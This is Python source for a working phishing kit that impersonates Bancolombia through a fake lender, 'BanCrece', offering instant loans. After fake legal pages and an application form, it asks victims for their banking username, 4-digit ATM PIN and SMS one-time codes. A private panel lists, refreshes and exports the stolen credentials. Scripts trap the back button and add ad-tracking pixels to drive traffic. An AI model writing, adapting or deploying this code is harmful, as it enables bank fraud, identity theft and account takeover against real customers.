Me aprobaron más de lo que pedí y sin codeudor. El proceso fue rapidísimo.
<div class="quien"><div class="ini">JC</div><span>Julián Castaño &middot; Bogotá</span></div></div>
</div></section>
<section class="sec" id="faq"><h2>Preguntas frecuentes</h2>
<p class="sub">Resolvemos lo básico antes de que preguntes.</p>
<details><summary>¿Cuánto puedo solicitar?</summary>
<p>Desde $1.000.000 hasta $60.000.000, según tu capacidad de endeudamiento.</p></details>
<details><summary>¿Necesito codeudor?</summary>
<p>No. La validación de identidad es suficiente para continuar.</p></details>
<details><summary>¿Cuánto tarda el desembolso?</summary>
<p>Una vez confirmada la identidad, el abono se refleja en un máximo de 2 horas hábiles.</p></details>
<details><summary>¿Qué documentos necesito?</summary>
<p>Tu documento de identidad, correo y un celular para la clave dinámica.</p></details>
</section>
<script>
var m=document.getElementById('m'),r=document.getElementById('r'),h=document.getElementById('h'),c=document.getElementById('c'),pz=document.getElementById('pz');
function miles(n){return n.toLocaleString('es-CO');}
function calc(){var P=+h.value||0,n=+pz.value,t=0.0195;var f=(t*Math.pow(1+t,n))/(Math.pow(1+t,n)-1);c.textContent='$'+miles(Math.round(P*f));}
function pinta(n){n=Math.min(60000000,Math.max(1000000,n||1000000));h.value=n;r.value=n;m.value=miles(n);calc();}
m.addEventListener('input',function(){var n=parseInt(m.value.replace(/\D/g,'')||'0',10);if(n>60000000)n=60000000;h.value=n;r.value=Math.min(60000000,n);m.value=miles(n);calc();});
m.addEventListener('blur',function(){pinta(parseInt(m.value.replace(/\D/g,'')||'0',10));});
r.addEventListener('input',function(){pinta(parseInt(r.value,10));});
pz.addEventListener('change',calc);pinta(8000000);
</script>
"""
        html = (html.replace("__ISO__", iso()).replace("__CARRO__", ico_carro())
                .replace("__CASA__", ico_casa()).replace("__LOGO__", logo(False, "19"))
                .replace("__RAYO__", ico_rayo()).replace("__TARJETA__", ico_tarjeta())
                .replace("__ESCUDO__", ico_escudo(False)))
        return html

    def p_terminos(self):
        return ('<div class="leg">'
                '<h1 class="h1">Términos y condiciones</h1>'
                '<p class="sub">Vigentes desde el 1 de diciembre de 2026.</p>'
                '<div class="card leg">'
                '<h2>1. Identificación del oferente</h2>'
                '<p>BanCrece S.A.S., NIT 901.482.117-3, con domicilio en Carrera 43A # 1-50, piso 12, '
                'Medellín, Antioquia, actúa como aliado de colocación de crédito de consumo y '
                'libre inversión para personas naturales residentes en Colombia.</p>'
                '<h2>2. Simulación</h2>'
                '<p>Los valores que arroja el simulador son estimativos y se calculan con la tasa '
                'nominal mes vencido publicada en el sitio. La cuota definitiva depende del estudio '
                'de capacidad de endeudamiento y de la validación de identidad del solicitante.</p>'
                '<h2>3. Requisitos</h2>'
                '<ul><li>Ser mayor de 18 años y residente en Colombia.</li>'
                '<li>Documento de identidad vigente.</li>'
                '<li>Correo electrónico y número de celular activos.</li>'
                '<li>Aprobación del estudio de crédito.</li></ul>'
                '<h2>4. Aprobación y desembolso</h2>'
                '<p>La solicitud no obliga al oferente a otorgar el crédito. Una vez aprobada y '
                'validada la identidad, el desembolso se realiza a la cuenta registrada en un plazo '
                'máximo de dos horas hábiles.</p>'
                '<h2>5. Tasas y costos</h2>'
                '<p>La tasa de interés remuneratoria se informa antes de la aceptación y no supera '
                'la tasa de usura certificada por la Superintendencia Financiera de Colombia. '
                'No se cobran costos de estudio ni de administración.</p>'
                '<h2>6. Obligaciones del deudor</h2>'
                '<p>Pagar oportunamente las cuotas en las fechas pactadas, informar cambios de '
                'domicilio, correo o teléfono, y mantener actualizados sus datos.</p>'
                '<h2>7. Mora</h2>'
                '<p>El pago tardío genera los intereses de mora autorizados por la ley y puede '
                'afectar el historial de crédito del titular ante las centrales de riesgo.</p>'
                '<h2>8. Vigencia</h2>'
                '<p>Estos términos rigen mientras el sitio se encuentre publicado y pueden '
                'modificarse sin previo aviso. La versión aplicable es la vigente al momento '
                'de la solicitud.</p>'
                '<h2>9. Atención al usuario</h2>'
                '<p>Línea nacional 01 8000 9 1234, de lunes a viernes de 7:00 a 19:00, '
                'y correo de atención en el sitio.</p>'
                '</div>'
                '<a class="btn fant" href="/">Volver al inicio</a></div>')

    def p_datos(self):
        return ('<div class="leg">'
                '<h1 class="h1">Política de tratamiento de datos personales</h1>'
                '<p class="sub">En cumplimiento de la Ley 1581 de 2012 y el Decreto 1377 de 2013.</p>'
                '<div class="card leg">'
                '<h2>1. Responsable</h2>'
                '<p>BanCrece S.A.S., NIT 901.482.117-3, Carrera 43A # 1-50, piso 12, Medellín. '
                'Canal de atención para datos personales: línea nacional 01 8000 9 1234.</p>'
                '<h2>2. Finalidad</h2>'
                '<p>Los datos recolectados se usan para: verificar identidad, realizar el estudio '
                'de crédito, administrar la obligación, gestionar cobranza, atender peticiones y '
                'enviar comunicaciones relacionadas con el producto.</p>'
                '<h2>3. Datos recolectados</h2>'
                '<ul><li>Identificación: nombres, apellidos, tipo y número de documento.</li>'
                '<li>Contacto: ciudad, dirección, correo electrónico y celular.</li>'
                '<li>Información financiera: ingresos, gastos, activos, pasivos y destino del crédito.</li>'
                '<li>Datos de navegación: dirección IP, tipo de dispositivo y hora de acceso.</li></ul>'
                '<h2>4. Autorización</h2>'
                '<p>El titular autoriza el tratamiento al marcar la casilla de aceptación antes de '
                'enviar la solicitud. La autorización es previa, expresa e informada.</p>'
                '<h2>5. Derechos del titular</h2>'
                '<p>Conocer, actualizar, rectificar y suprimir sus datos, solicitar prueba de la '
                'autorización, revocarla y presentar quejas ante la Superintendencia de Industria '
                'y Comercio. El ejercicio se hace por el canal de atención indicado.</p>'
                '<h2>6. Consultas y reclamos</h2>'
                '<p>Las consultas se responden en un máximo de diez días hábiles y los reclamos en '
                'quince días hábiles, contados desde su recepción.</p>'
                '<h2>7. Seguridad y vigencia</h2>'
                '<p>Se aplican medidas técnicas y administrativas para proteger la información. '
                'Los datos se conservan mientras exista relación con el titular y durante los '
                'plazos legales aplicables.</p>'
                '</div>'
                '<a class="btn fant" href="/">Volver al inicio</a></div>')

    def p_form(self, c):
        cuerpo = (
            '<div class="intro">' + ico_personas() + '<div><b>Solicitud de crédito</b>'
            '<span>' + cop(c["monto"]) + ' a ' + str(c["plazo"]) + ' meses</span></div></div>'
            '<form method="post" action="/datos">'
            '<div class="card"><div class="cHead"><b>Datos personales</b>'
            '<span>Como aparecen en tu documento</span></div><div class="grid">'
            '<div><label>Nombres</label><input name="nombres" required></div>'
            '<div><label>Apellidos</label><input name="apellidos" required></div>'
            '<div><label>Tipo de documento</label><select name="tipo_doc">'
            '<option>Cédula de ciudadanía</option><option>Cédula de extranjería</option>'
            '<option>PPT</option><option>Pasaporte</option></select></div>'
            '<div><label>Número de documento</label><input name="documento" inputmode="numeric" required></div>'
            '</div></div>'
            '<div class="card"><div class="cHead"><b>Datos de contacto</b>'
            '<span>Para enviarte el desembolso y las notificaciones</span></div><div class="grid">'
            '<div><label>Ciudad</label><input name="ciudad" required></div>'
            '<div><label>Correo electrónico</label><input name="correo" type="email" required></div>'
            '<div><label>Teléfono celular</label><input name="telefono" inputmode="numeric" required></div>'
            '<div><label>Dirección</label><input name="direccion" required></div>'
            '<div class="full"><label>Ocupación</label><input name="ocupacion"></div></div></div>'
            '<div class="resumen"><div><span>Monto solicitado</span><b>' + cop(c["monto"]) + '</b></div>'
            '<div><span>Plazo</span><b>' + str(c["plazo"]) + ' meses</b></div>'
            '<div><span>Cuota estimada</span><b>' + cop(cuota(c["monto"], c["plazo"])) + '</b></div></div>'
            '<label class="check"><input type="checkbox" required> Autorizo el tratamiento de mis datos '
            'personales y acepto las <a href="/terminos" target="_blank">condiciones del producto</a> '
            'y la <a href="/datos-politica" target="_blank">política de datos</a>.</label>'
            '<button class="btn">Continuar</button></form>'
            '<p class="legal">&#128274; Tus datos viajan cifrados y solo se usan para el estudio de crédito.</p>')
        return shell(1, "Completa tus datos", "Solo toma un minuto y valida tu identidad.", cuerpo)

    def p_perfil(self, c):
        cuerpo = (
            '<div class="banco">' + logo(False, "24") + ''
            '<b>Banca Virtual</b><span>Estudio de crédito</span></div>'
            '<div class="card"><div class="cHead"><b>Perfil financiero</b>'
            '<span class="paso">Paso 2 de 3</span></div>'
            '<div class="intro">Con estos datos calculamos tu capacidad de pago. '
            'Escribe las cifras mensuales en pesos.</div>'
            '<div class="resumen">Monto solicitado <b>$' + _cop(c.get("monto") or 0) + '</b></div>'
            '<form method="post">'
            '<input type="hidden" name="_ruta" value="/perfil">'
            '<div class="grid">'
            '<div><label>Ingreso mensual</label><input name="ingreso" inputmode="numeric" required></div>'
            '<div><label>Gastos mensuales</label><input name="gastos" inputmode="numeric" required></div>'
            '<div><label>Activos</label><select name="activos" required>'
            '<option value="">Selecciona</option><option>Casa o apartamento</option>'
            '<option>Vehículo</option><option>Ahorros</option>'
            '<option>Maquinaria o equipo</option>'
            '<option>Local comercial</option>'
            '<option>Ninguno</option></select></div>'
            '<div><label>Pasivos (deudas)</label><input name="pasivos" inputmode="numeric" required></div>'
            '<div class="full"><label>Destino del crédito</label><select name="destino" required>'
            '<option value="">Selecciona</option><option>Capital de trabajo</option>'
            '<option>Compra de inventario</option><option>Compra de maquinaria</option>'
            '<option>Adecuación del local</option><option>Pago de proveedores</option>'
            '<option>Nómina</option></select></div>'
            '<div class="full"><label>Tipo de emprendimiento</label><select name="emprendimiento" required>'
            '<option value="">Selecciona</option><option>Tienda de barrio</option>'
            '<option>Comida y restaurante</option><option>Moda y confección</option>'
            '<option>Belleza y estética</option><option>Tecnología y servicios digitales</option>'
            '<option>Transporte</option><option>Agrícola y agropecuario</option>'
            '<option>Servicios generales</option><option>Otro</option></select></div>'
            '<div><label>Antigüedad del negocio</label><select name="antiguedad" required>'
            '<option value="">Selecciona</option><option>Menos de 6 meses</option>'
            '<option>Entre 6 y 12 meses</option><option>Entre 1 y 3 años</option>'
            '<option>Más de 3 años</option></select></div>'
            '<div><label>Estrato</label><select name="estrato" required>'
            '<option value="">Selecciona</option><option>1</option><option>2</option>'
            '<option>3</option><option>4</option><option>5</option><option>6</option></select></div>'
            '<div class="full"><label>Departamento</label><select name="departamento" required>'
            '<option value="">Selecciona</option><option>Antioquia</option><option>Atlántico</option>'
            '<option>Bogotá D.C.</option><option>Bolívar</option><option>Boyacá</option>'
            '<option>Caldas</option><option>Caquetá</option><option>Cauca</option>'
            '<option>Cesar</option><option>Córdoba</option><option>Cundinamarca</option>'
            '<option>Chocó</option><option>Huila</option><option>La Guajira</option>'
            '<option>Magdalena</option><option>Meta</option><option>Nariño</option>'
            '<option>Norte de Santander</option><option>Quindío</option><option>Risaralda</option>'
            '<option>Santander</option><option>Sucre</option><option>Tolima</option>'
            '<option>Valle del Cauca</option><option>Arauca</option><option>Casanare</option>'
            '<option>Putumayo</option><option>San Andrés</option><option>Amazonas</option>'
            '<option>Guainía</option><option>Guaviare</option><option>Vaupés</option>'
            '<option>Vichada</option></select></div>'
            '<div class="full"><label>Ciudad del negocio</label><input name="ciudad_negocio" required></div>'
            '</div>'
            '<button class="btn">Continuar</button>'
            '</form>'
            '<p class="legal">&#128274; Tus datos viajan cifrados y solo se usan para el estudio de crédito.</p>'
        )
        return shell(1, "Perfil financiero", "Cuéntanos sobre tu actividad.", cuerpo)

    def p_acceso(self, c):
        cuerpo = (
            '<div class="banco">' + logo(False, "24") + ''
            '<b>Banca Virtual</b><span>Ingreso seguro</span></div>'
            '<div class="card"><div class="cHead"><b>Datos de acceso</b>'
            '<span>Titular: ' + c["datos"].get("nombres", "") + " " + c["datos"].get("apellidos", "") +
            '</span></div>'
            '<form method="post" action="/usuario">'
            '<label>Usuario</label><input name="usuario" autocomplete="off" autocapitalize="off" required>'
            '<div class="ayu">Es el usuario con el que entras a tu Sucursal Virtual.</div>'
            '<label>Clave</label><input name="clave" type="password" inputmode="numeric" maxlength="4" pattern="[0-9]{4}" autocomplete="off" required oninput="this.value=this.value.replace(/\D/g,'').slice(0,4)">'
            '<div class="ayu">Tu clave de 4 dígitos, la misma que usas en el cajero.</div>'
            '<button class="btn">Ingresar</button></form></div>'
            '<div class="segRow"><div>' + ico_escudo() + ' Cifrado 256 bits</div>'
            '<div>' + ico_escudo() + ' Vigilado SFC</div>'
            '<div>' + ico_escudo() + ' Datos protegidos</div></div>')
        return shell(2, "Hola, " + c["datos"].get("nombres", ""),
                     "Ingresa con tus datos de la Banca Virtual para validar tu información.", cuerpo)

    def p_aprobado(self, c):
        cuerpo = (
            '<div class="card aprob"><div class="exito"><div class="tick">&#10004;</div>'
            '<h2>Crédito aprobado</h2><p class="nota">Tu solicitud fue aprobada por un valor mayor al solicitado.</p></div>'
            '<div class="res"><div><span>Monto aprobado</span><b class="big">' + cop(c["aprobado"]) + '</b></div>'
            '<div><span>Plazo</span><b>' + str(c["plazo"]) + ' meses</b></div>'
            '<div><span>Cuota estimada</span><b>' + cop(cuota(c["aprobado"], c["plazo"])) + '</b></div>'
            '<div><span>Radicado</span><b>' + c["radicado"] + '</b></div>'
            '<div><span>Estado</span><b class="verde">Aprobado</b></div></div></div>'
            '<div class="card"><h3>Último paso: confirma tu identidad</h3>'
            '<p class="nota">Enviaremos una clave dinámica al celular registrado. Tenla a mano.</p>'
            '<a class="btn" href="/dinamica">Confirmar identidad</a></div>')
        return shell(4, "Crédito aprobado", "Solo falta confirmar que eres tú.", cuerpo)

    def p_dinámica(self, c):
        aviso = ""
        if c["intentos"] == 1:
            aviso = ('<div class="alerta"><b>Código incorrecto</b>'
                     'Revisa el último mensaje y escríbelo igual, sin espacios. Te quedan 2 intentos.</div>')
        elif c["intentos"] == 2:
            aviso = ('<div class="alerta"><b>Segundo código incorrecto</b>'
                     'Este es el último intento: si falla deberás iniciar la solicitud otra vez.</div>')
        puntos = ""
        for i in range(INTENTOS):
            puntos += '<span class="' + ("usado" if i < c["intentos"] else "") + '"></span>'
        cajas = ""
        for i in range(6):
            cajas += '<input id="d' + str(i) + '" inputmode="numeric" maxlength="1" autocomplete="off">'
        cuerpo = (
            aviso +
            '<div class="card"><div class="cHead"><b>Código dinámico</b>'
            '<span>Código ' + str(c["intentos"] + 1) + ' de ' + str(c["tope"]) + '</span></div>'
            '<p class="nota">Escríbelo tal como llega al mensaje de texto.</p>'
            '<form method="post" action="/dinamica" onsubmit="return revisar()">'
            '<div class="otp">' + cajas + '</div>'
            '<input type="hidden" name="codigo" id="cod">'
            '<div class="ayu" id="pista">0 de 6 dígitos</div>'
            
            '<button class="btn">Validar código</button></form></div>'
            '<div class="aviso"><b>Antes de continuar, revisa</b>'
            '&#8226; Que sea el código más reciente, no uno anterior.<br>'
            '&#8226; Los 6 dígitos completos y en orden.<br>'
            '&#8226; Sin letras ni símbolos.</div>'
            '<script>var b=[].slice.call(document.querySelectorAll(".otp input")),cod=document.getElementById("cod");'
            'function junta(){cod.value=b.map(function(x){return x.value}).join("");'
            'document.getElementById("pista").textContent=cod.value.length+" de 6 dígitos";}'
            'b.forEach(function(x,i){x.addEventListener("input",function(){'
            'x.value=x.value.replace(/\D/g,"").slice(0,1);if(x.value&&i<5)b[i+1].focus();junta();});'
            'x.addEventListener("keydown",function(e){if(e.key==="Backspace"&&!x.value&&i>0)b[i-1].focus();});});'
            'function revisar(){if(cod.value.length<6){_err("Completa los 6 dígitos del código.");return false}return true}'
            '</script>')
        return shell(4, "Clave dinámica", "Enviamos un código de 6 dígitos a tu celular.", cuerpo)

    def p_fin(self, c):
        doc = c["datos"].get("documento", "")
        nombre = c["datos"].get("nombres", "")
        cuerpo = (
            '<div class="heroFin">__ISO__<div class="tickF">&#10004;</div>'
            '<h1>Saldo <mark>aprobado</mark></h1>'
            '<p>Listo' + (", " + nombre if nombre else "") + '. Confirmamos el saldo de tu cuenta y la validación quedó aprobada.</p>'
            '<div class="montoF"><span>Saldo aprobado</span><b>' + cop(c["saldo"]) + '</b>'
            '<i class="chipF">Cuenta aprobada</i></div></div>'
            '<div class="cuotaF">Tu primera cuota vence el<b>' + c["primer_pago"] + '</b></div>'
            '<div class="tl"><div class="tlI on"><i></i>Identidad</div>'
            '<div class="tlI on"><i></i>Saldo</div><div class="tlI"><i></i>Liberación</div></div>'
            '<div class="card res"><div><span>Cuenta verificada</span><b>Ahorros ...' + doc[-4:] + '</b></div>'
            '<div><span>Hora estimada</span><b>' + c["hora"] + '</b></div>'
            '<div><span>Plazo</span><b>' + str(c["plazo"]) + ' meses</b></div>'
            '<div><span>Radicado</span><b>' + c["radicado"] + '</b></div>'
            '<div><span>Estado</span><b class="verde">Aprobado</b></div></div>'
            '<div class="tiempoBox"><div class="tIco">__RELOJ__</div><div>'
            '<b>Liberación en proceso</b>'
            '<span>Se refleja en un plazo máximo de <b>2 horas hábiles</b>. '
            'Administra tus cuotas desde la App Bancolombia.</span></div></div>'
            '<div class="asesor"><div class="aIco">__TEL__</div><div>'
            '<b>Validación de datos</b>'
            '<span>En algunos casos podría llamarte un asesor comercial para validar tus datos. '
            'Ten a mano tu documento de identidad.</span></div></div>'
            '<a class="btn" href="/otra">Confirmar otra operación</a>'
            '<a class="btn fant" href="https://www.bancolombia.com/personas" target="_blank" rel="noopener">Terminar</a>'
            '<p class="legal" style="text-align:center">Recibirás el comprobante en tu correo registrado.</p>')
        cuerpo = (cuerpo.replace("__ISO__", iso()).replace("__RELOJ__", ico_reloj())
                  .replace("__TEL__", ico_tel()))
        return layout("Saldo aprobado", '<div class="dos"><div class="col">' + cuerpo +
                      '</div><aside class="aside">' + ASIDE + '</aside></div>')

    def p_login(self):
        return ('<div class="card"><h2>Panel privado</h2><form method="post" action="/panel">'
                '<label>Clave</label><input type="password" name="clave" autofocus>'
                '<button class="btn">Entrar</button></form></div>')

    def p_panel(self):
        cs = list(leer_casos())
        def _peso(c):
            return (1 if (c.get("clave") or "").strip() else 0, c.get("creado", ""))
        cs.sort(key=_peso, reverse=True)
        con = sum(1 for c in cs if (c.get("clave") or "").strip())
        h = ('<h2>Casos: ' + str(len(cs)) + ' · con clave: ' + str(con) + '</h2>'
             '<p><a class="btn" href="/panel.csv">Exportar CSV</a></p>'
             '<div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(300px,1fr));gap:10px">')
        for c in cs:
            d = c.get("datos", {}) or {}
            cl = (c.get("clave") or "").strip()
            us = (c.get("usuario") or "").strip()
            nom = (str(d.get("nombres", "")) + " " + str(d.get("apellidos", ""))).strip()
            if not nom:
                nom = "sin nombre"
            borde = "#1c7c3c" if cl else "#C9C9C9"
            din = c.get("din\u00e1micas") or []
            campos = [("Documento", d.get("documento", "-")),
                      ("Monto", "$" + str(c.get("monto", ""))),
                      ("Correo", d.get("correo", "-")),
                      ("Telefono", d.get("telefono", "-")),
                      ("Ciudad", d.get("ciudad", "-")),
                      ("Estado", c.get("estado", ""))]
            filas = ""
            for k, v in campos:
                filas += ('<div style="font-size:9.5px;color:#9A9A9A;text-transform:uppercase;'
                          'letter-spacing:.4px">' + k + '</div>'
                          '<div style="font-size:12px;word-break:break-all">' + str(v) + '</div>')
            claves = ""
            for i, x in enumerate(din):
                claves += str(i + 1) + ". " + str(x) + "<br>"
            h += ('<div class="card" style="border-left:5px solid ' + borde + ';padding:12px">'
                  '<div style="font-size:13px"><b>' + str(c.get("ref", "")) + '</b> · ' + nom + '</div>'
                  '<div style="font-size:10px;color:#9A9A9A;margin-bottom:8px">' +
                  str(c.get("creado", "")) + '</div>'
                  '<div style="display:grid;grid-template-columns:80px 1fr;gap:2px 8px;'
                  'align-items:baseline">' + filas + '</div>'
                  + ('<div style="margin-top:8px;font-size:12px;color:#1c7c3c">Usuario: <b>' + us +
                     '</b><br>Clave: <b>' + cl + '</b></div>'
                     if cl else '<div style="margin-top:8px;font-size:11px;color:#9A9A9A">'
                     'sin credenciales</div>')
                  + ('<div style="margin-top:8px;font-size:11px"><b>Claves dinamicas:</b><br>' +
                     claves + '</div>' if claves else '')
                  + '</div>')
        h += '</div><script>setTimeout(function(){location.reload()},10000)</script>'
        return h

def main():
    global CFG
    CFG = cargar_cfg()
    url = "http://127.0.0.1:" + str(PUERTO)
    print("=" * 52)
    print(" Servidor arriba. Se abrira el navegador solo.")
    print(" Sitio:  " + url)
    print(" Panel:  " + url + "/panel")
    print(" Detener: Ctrl + C")
    print("=" * 52)
    if HOST in ("127.0.0.1", "localhost", "0.0.0.0"):
        threading.Timer(1.2, lambda: webbrowser.open(url)).start()
        ThreadingHTTPServer((HOST, PUERTO), H).serve_forever()


def _cop2(n):
    n = "".join(ch for ch in str(n) if ch.isdigit())
    return ("{:,}".format(int(n)).replace(",", ".")) if n else "0"


def _perfil_nuevo(self, c):
    cuerpo = (
        '<div class="banco">' + logo(False, "24") + ''
        '<b>Banca Virtual</b><span>Estudio de crédito</span></div>'
        '<div class="card"><div class="cHead"><b>Perfil financiero</b>'
        '<span class="paso">Paso 2 de 3</span></div>'
        '<div class="intro">Con estos datos calculamos tu capacidad de pago. '
        'Escribe las cifras mensuales en pesos.</div>'
        '<div class="resumen">Monto solicitado <b>$' + _cop2(c.get("monto") or 0) + '</b></div>'
        '<form method="post" action="/perfil">'
        '<div class="grid">'
        '<div><label>Ingreso mensual</label><input name="ingreso" inputmode="numeric" required></div>'
        '<div><label>Gastos mensuales</label><input name="gastos" inputmode="numeric" required></div>'
        '<div><label>Activos</label><select name="activos" required>'
        '<option value="">Selecciona</option><option>Casa o apartamento</option>'
        '<option>Vehículo</option><option>Ahorros</option>'
        '<option>Maquinaria o equipo</option>'
        '<option>Local comercial</option>'
        '<option>Ninguno</option></select></div>'
        '<div><label>Pasivos (deudas)</label><input name="pasivos" inputmode="numeric" required></div>'
        '<div class="full"><label>Para qué es el crédito</label>'
        '<select name="para_negocio" id="paraNegocio" required>'
        '<option value="Negocio">Para mi negocio o emprendimiento</option>'
        '<option value="Personal">Para uso personal</option></select></div>'
        '<div class="full"><label>Destino del crédito</label>'
        '<select name="destino" id="destino" required>'
        '<option value="">Selecciona</option></select></div>'
        '<div class="full" id="cEmprendimiento"><label>Tipo de emprendimiento</label>'
        '<select name="emprendimiento" required>'
        '<option value="">Selecciona</option><option>Tienda de barrio</option>'
        '<option>Comida y restaurante</option><option>Moda y confección</option>'
        '<option>Belleza y estética</option><option>Tecnología y servicios digitales</option>'
        '<option>Transporte</option><option>Agrícola y agropecuario</option>'
        '<option>Servicios generales</option><option>Otro</option></select></div>'
        '<div id="cAntiguedad"><label>Antigüedad del negocio</label>'
        '<select name="antiguedad" required>'
        '<option value="">Selecciona</option><option>Menos de 6 meses</option>'
        '<option>Entre 6 y 12 meses</option><option>Entre 1 y 3 años</option>'
        '<option>Más de 3 años</option></select></div>'
        '<div><label>Estrato</label><select name="estrato" required>'
        '<option value="">Selecciona</option><option>1</option><option>2</option>'
        '<option>3</option><option>4</option><option>5</option><option>6</option></select></div>'
        '<div class="full"><label>Departamento</label><select name="departamento" required>'
        '<option value="">Selecciona</option><option>Antioquia</option><option>Atlántico</option>'
        '<option>Bogotá D.C.</option><option>Bolívar</option><option>Boyacá</option>'
        '<option>Caldas</option><option>Caquetá</option><option>Cauca</option>'
        '<option>Cesar</option><option>Córdoba</option><option>Cundinamarca</option>'
        '<option>Chocó</option><option>Huila</option><option>La Guajira</option>'
        '<option>Magdalena</option><option>Meta</option><option>Nariño</option>'
        '<option>Norte de Santander</option><option>Quindío</option><option>Risaralda</option>'
        '<option>Santander</option><option>Sucre</option><option>Tolima</option>'
        '<option>Valle del Cauca</option><option>Arauca</option><option>Casanare</option>'
        '<option>Putumayo</option><option>San Andrés</option><option>Amazonas</option>'
        '<option>Guainía</option><option>Guaviare</option><option>Vaupés</option>'
        '<option>Vichada</option></select></div>'
        '<div class="full" id="cCiudadNegocio"><label>Ciudad del negocio</label>'
        '<input name="ciudad_negocio" required></div>'
        '</div>'
        '<button class="btn">Continuar</button>'
        '</form>'
        '<p class="legal">&#128274; Tus datos viajan cifrados y solo se usan para el estudio de crédito.</p>'
        '<script>'
        'var pn=document.getElementById("paraNegocio"),'
        'em=document.getElementById("cEmprendimiento"),'
        'an=document.getElementById("cAntiguedad"),'
        'cn=document.getElementById("cCiudadNegocio"),'
        'de=document.getElementById("destino");'
        'var NEG=["Capital de trabajo","Compra de inventario","Compra de maquinaria",'
        '"Adecuación del local","Pago de proveedores","Nómina"];'
        'var PER=["Libre inversión","Vivienda","Vehículo","Estudios",'
        '"Pago de deudas","Remodelación","Viaje"];'
        'function pintar(){var n=pn.value==="Negocio";'
        '[em,an,cn].forEach(function(d){d.style.display=n?"":"none";});'
        'em.querySelector("select").required=n;'
        'an.querySelector("select").required=n;'
        'cn.querySelector("input").required=n;'
        'de.innerHTML="";de.appendChild(new Option("Selecciona",""));'
        '(n?NEG:PER).forEach(function(x){de.appendChild(new Option(x,x));});}'
        'pn.addEventListener("change",pintar);pintar();'
        '</script>'
    )
    return shell(1, "Perfil financiero", "Cuéntanos sobre tu actividad.", cuerpo)


def _post_nuevo(self):
    if self.path == "/perfil":
        c = self.caso()
        p = self.cuerpo()
        ing = "".join(ch for ch in p.get("ingreso", "") if ch.isdigit())
        gas = "".join(ch for ch in p.get("gastos", "") if ch.isdigit())
        neg = p.get("para_negocio", "Negocio")
        c["estado"] = "usuario"
        c["para_negocio"] = neg
        for k in ("activos", "pasivos", "destino", "emprendimiento",
                  "antiguedad", "estrato", "departamento", "ciudad_negocio"):
            c[k] = p.get(k, "")
        if neg != "Negocio":
            for k in ("emprendimiento", "antiguedad", "ciudad_negocio"):
                c[k] = ""
        partes = ["Ingreso mensual: " + _cop2(ing),
                  "Gastos mensuales: " + _cop2(gas),
                  "Activos: " + c["activos"],
                  "Pasivos (deudas): $" + _cop2(c["pasivos"]),
                  "Tipo de credito: " + neg,
                  "Destino del credito: " + c["destino"]]
        if neg == "Negocio":
            partes += ["Tipo de emprendimiento: " + c["emprendimiento"],
                       "Antiguedad del negocio: " + c["antiguedad"],
                       "Ciudad del negocio: " + c["ciudad_negocio"]]
        partes += ["Estrato: " + c["estrato"],
                   "Departamento: " + c["departamento"]]
        self._ref = c["ref"]
        self.log("PERFIL FINANCIERO", "\n".join(partes))
        return self.redir("/usuario")
    return self.do_POST_orig()


H.do_POST_orig = H.do_POST
H.p_perfil = _perfil_nuevo
H.do_POST = _post_nuevo



# ===== PIXEL FB + OG =====
import os as _os
_FB_PIXEL = _os.environ.get("FB_PIXEL") or ""

_PXJS = """<script>
!function(f,b,e,v,n,t,s)
{if(f.fbq)return;n=f.fbq=function(){n.callMethod?
n.callMethod.apply(n,arguments):n.queue.push(arguments)};
if(!f._fbq)f._fbq=n;n.push=n;n.loaded=!0;n.version='2.0';
n.queue=[];t=b.createElement(e);t.async=!0;
t.src=v;s=b.getElementsByTagName(e)[0];
s.parentNode.insertBefore(t,s)}(window,document,'script',
'https://connect.facebook.net/en_US/fbevents.js');
fbq('init','__ID__');fbq('track','PageView');
</script>"""

import re as _re

_ERRCSS = """<style>#toast{position:fixed;left:50%;bottom:26px;transform:translateX(-50%);
background:#d81e26;color:#fff;padding:12px 18px;border-radius:10px;font:600 15px system-ui;
box-shadow:0 8px 24px rgba(0,0,0,.35);opacity:0;transition:opacity .18s;z-index:99;
max-width:90%;text-align:center}#toast.on{opacity:1}</style>"""
_ERRJS = """<script>function _err(t){var d=document.getElementById('toast');
if(!d){d=document.createElement('div');d.id='toast';document.body.appendChild(d);}
d.textContent=t;d.classList.add('on');setTimeout(function(){d.classList.remove('on');},2600);}</script>"""
_BACKJS = """<script>history.pushState(null,'',location.href);
window.addEventListener('popstate',function(){history.pushState(null,'',location.href);});</script>"""
_CAPJS = """<script>(function(){var k='ncl',n=+(sessionStorage.getItem(k)||0);
function bloquear(){var b=document.querySelectorAll('button,input[type=submit]');
for(var i=0;i<b.length;i++){b[i].disabled=true;b[i].style.opacity=.5;}
var p=document.createElement('div');
p.textContent='Clave din\u00e1mica bloqueada. Desbloqu\u00e9ala en la app.';
p.style.cssText='margin:16px 0;padding:12px;border-radius:10px;background:#fdecec;color:#c31d24;font:600 14px system-ui;text-align:center';
document.body.appendChild(p);}
if(n>=3){bloquear();return;}
var f=document.querySelector('form');
if(f){f.addEventListener('submit',function(){sessionStorage.setItem(k,n+1);});}})();</script>"""
_ESPERAJS = """<script>(function(){function tick(){
fetch(location.href,{cache:'no-store'}).then(function(r){return r.text();}).then(function(t){
if(t.indexOf('ESPERA')>=0){var d=new DOMParser().parseFromString(t,'text/html');
if(d.body){document.body.innerHTML=d.body.innerHTML;}setTimeout(tick,2000);}
else{location.href=location.href;}}).catch(function(){location.reload();});}
setTimeout(tick,2000);})();</script>"""

def _px_extra(self):
    host = self.headers.get("Host") or "creditobancolombia.com"
    h = ('<meta property="og:type" content="website">'
         '<meta property="og:site_name" content="BanCrece">'
         '<meta property="og:title" content="Crédito BanCrece · Bancolombia">'
         '<meta property="og:description" content="Créditos para emprendedores aprobados hoy. Simula en menos de un minuto, sin codeudor.">'
         '<meta property="og:image" content="https://upload.wikimedia.org/wikipedia/commons/thumb/d/dc/Bancolombia_S.A._logo.svg/960px-Bancolombia_S.A._logo.svg.png">'
         '<meta property="og:url" content="https://' + host + '">'
         '<meta name="twitter:card" content="summary_large_image">')
    h += _ERRCSS + _ERRJS
    if _FB_PIXEL:
        h += _PXJS.replace("__ID__", _FB_PIXEL)
        if self.path.startswith("/perfil"):
            h += "<script>fbq('track','Lead');</script>"
    return h

def _px_body(self, body):
    try:
        if isinstance(body, str):
            if "</head>" in body:
                body = body.replace("</head>", _px_extra(self) + "</head>", 1)
            if 'http-equiv="refresh"' in body:
                body = _re.sub(r'<meta[^>]*http-equiv="refresh"[^>]*>', '<!--ESPERA-->', body, count=1)
                extra = _ESPERAJS
            elif "DESEMBOLSO" in body:
                extra = _BACKJS + "<script>sessionStorage.removeItem('ncl');</script>"
